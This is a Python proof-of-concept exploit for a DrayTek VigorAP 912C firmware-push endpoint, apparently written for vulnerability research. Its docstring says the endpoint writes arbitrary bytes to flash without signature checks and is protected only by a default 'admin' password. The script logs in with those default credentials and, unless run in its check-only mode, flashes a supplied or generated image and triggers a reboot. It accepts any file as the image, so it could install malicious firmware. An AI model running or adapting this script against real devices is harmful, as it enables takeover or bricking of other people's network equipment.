#!/usr/bin/env python3
"""PoC for DrayTek VigorAP 912C v1.4.15 (B14-10): APM firmware-push endpoint
POST /goform/setFwbyApm accepts arbitrary firmware bytes (no magic / CRC / product /
signature check) and is protected only by the admin password, which is "admin" by
default while "apmc_en" is "1" by default.

Handler (goahead+0x460634, websFormDefine("setFwbyApm") @0x465824):
  fields : fwlen (total length), fwtmplen (length of this chunk), fwsnum (chunk
           sequence number, must equal the server counter, starts at 0), data (base64)
  step 1 : base64-decode "data", append fwtmplen bytes to /var/apmtempfw
  step 2 : when fwtmplen == fwlen -> the staged file is parsed as a multipart body:
             --B\r\nContent-Disposition: form-data; name="filename"; filename="x"\r\n
             \r\n<PAYLOAD>\r\n--B--\r\n
           everything after the blank line is written with
             mtd erase firmware
             dd if=/var/apmtempfw ibs=1 skip=<off> | mtd -n write - firmware
           then: killall goahead (SIGRTMIN+2), "sleep 3 && reboot &"

usage:
  setFwbyApm_poc.py --host 192.168.1.2 [--port 80] [--user admin] [--password admin]
                    [--size 65536 | --image FILE | --check-only] [--out DIR]

  --check-only  authentication probes only, NOTHING is written to flash:
                  1) no credentials           -> HTTP 401 "APM Unauthorized"
                  2) wrong password           -> HTTP 401
                  3) right password, fwsnum=1 -> HTTP 500, handler logs "serial number error"
  (default)      uploads a text "image" of --size bytes (or FILE) and FLASHES it.
                 On a real device this replaces the firmware partition and reboots.
"""
import argparse, base64, json, os, socket, sys, time
from urllib.parse import urlencode

BOUNDARY = "----B14PoCBoundary7d1e5a"
HOST_HDR = "192.168.1.2"          # factory default LAN address of VigorAP 912C
MARK = b"B14-10 PoC image: not a DrayTek firmware (no uImage magic, no CRC, no signature)\n"


def make_image(size=65536):
    """Deliberately invalid 'firmware': plain text, starts with a marker line."""
    line = b"POC-FW-B14-10: arbitrary bytes accepted by /goform/setFwbyApm and written to flash\n"
    body = (MARK + line * (size // len(line) + 1))[:size]
    return body


def build_staged(payload, filename="poc.bin"):
    """The bytes that end up in /var/apmtempfw and that the handler re-parses."""
    head = ('--%s\r\nContent-Disposition: form-data; name="filename"; filename="%s"\r\n'
            'Content-Type: application/octet-stream\r\n\r\n' % (BOUNDARY, filename)).encode()
    return head + payload + ("\r\n--%s--\r\n" % BOUNDARY).encode()


def build_form(staged, seq=0):
    data = base64.b64encode(staged).decode()          # '+', '/' and '=' are percent-encoded
    return urlencode({"fwlen": len(staged), "fwtmplen": len(staged), "fwsnum": seq, "data": data}).encode()


def basic(user, password):
    return "Basic " + base64.b64encode(("%s:%s" % (user, password)).encode()).decode()


def raw_request(host, port, raw, timeout=40):
    """Send a raw HTTP request, return the raw response bytes (until EOF / timeout)."""
    s = socket.create_connection((host, port), timeout=timeout)
    s.settimeout(timeout)
    s.sendall(raw)
    chunks, err = [], None
    while True:
        try:
            b = s.recv(65536)
        except socket.timeout:
            err = "timeout"
            break
        except ConnectionError as e:          # ECONNRESET when the daemon is killed mid-request
            err = "%s" % e
            break
        if not b:
            break
        chunks.append(b)
    s.close()
    return b"".join(chunks), err


def http_post(path, body, auth=None, host=HOST_HDR):
    h = ["POST %s HTTP/1.0" % path, "Host: %s" % host, "Content-Type: application/x-www-form-urlencoded",
         "Content-Length: %d" % len(body), "Connection: close"]
    if auth:
        h.append("Authorization: %s" % auth)
    return ("\r\n".join(h) + "\r\n\r\n").encode() + body


def http_get(path="/login.asp", host=HOST_HDR):
    return ("GET %s HTTP/1.0\r\nHost: %s\r\nConnection: close\r\n\r\n" % (path, host)).encode()


def status_line(resp):
    return resp.split(b"\r\n", 1)[0].decode("latin1") if resp else "(no response)"


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--host", required=True)
    ap.add_argument("--port", type=int, default=80)
    ap.add_argument("--user", default="admin")
    ap.add_argument("--password", default="admin")
    ap.add_argument("--image", help="file to flash (default: generated text image)")
    ap.add_argument("--size", type=int, default=65536)
    ap.add_argument("--check-only", action="store_true")
    ap.add_argument("--seq", type=int, default=0)
    ap.add_argument("--out", help="directory for request/response dumps")
    a = ap.parse_args()

    payload = open(a.image, "rb").read() if a.image else make_image(a.size)
    staged = build_staged(payload)
    form = build_form(staged, a.seq)
    P = "/goform/setFwbyApm"

    small = lambda seq=1: build_form(build_staged(make_image(256)), seq)   # fwsnum=1 -> rejected, nothing staged
    probes = [
        ("no credentials", P, small(), None),
        ("wrong password (admin:wrongpw)", P, small(), basic(a.user, "wrongpw")),
        ("right password in the user field only (admin-as-user:wrongpw), fwsnum=1",
         P, small(), basic(a.password, "wrongpw")),
        ("default credentials (admin:admin), bad chunk sequence fwsnum=1 -> nothing staged",
         P, small(), basic(a.user, a.password)),
    ]
    if not a.check_only:
        probes.append(("UPLOAD: default password, fwsnum=0, %d byte text image" % len(payload),
                       P, form, basic(a.user, a.password)))

    results = []
    for i, (title, path, body, auth) in enumerate(probes, 1):
        raw = http_post(path, body, auth)
        t0 = time.time()
        resp, err = raw_request(a.host, a.port, raw)
        dt = time.time() - t0
        head = resp.split(b"\r\n\r\n", 1)[0].decode("latin1")
        print("### %d. %s\n> %s\n< %s\n  (%d response bytes, %.2fs%s)\n" % (
            i, title, head.split("\r\n")[0] if raw else "", status_line(resp), len(resp), dt,
            ", " + err if err else ""))
        for ln in head.split("\r\n")[1:]:
            if ln.lower().startswith(("www-authenticate", "content-type")):
                print("  %s" % ln)
        body_txt = resp.split(b"\r\n\r\n", 1)[1] if b"\r\n\r\n" in resp else b""
        if body_txt.strip():
            print("  body: %s" % body_txt.strip()[:200].decode("latin1"))
        print()
        if a.out:
            os.makedirs(a.out, exist_ok=True)
            with open(os.path.join(a.out, "probe_%d" % i), "wb") as f:
                f.write(b"$ " + title.encode() + b"\n" + raw[:600] + (b"... [%d body bytes]" % len(body) if len(raw) > 600 else b"")
                        + b"\n---- response (%d bytes, %.2fs%s) ----\n" % (len(resp), dt, (", " + err).encode() if err else b"") + resp)
        results.append({"n": i, "title": title, "status": status_line(resp), "bytes": len(resp),
                        "seconds": round(dt, 2), "error": err})
    print(json.dumps(results, indent=1))


if __name__ == "__main__":
    main()
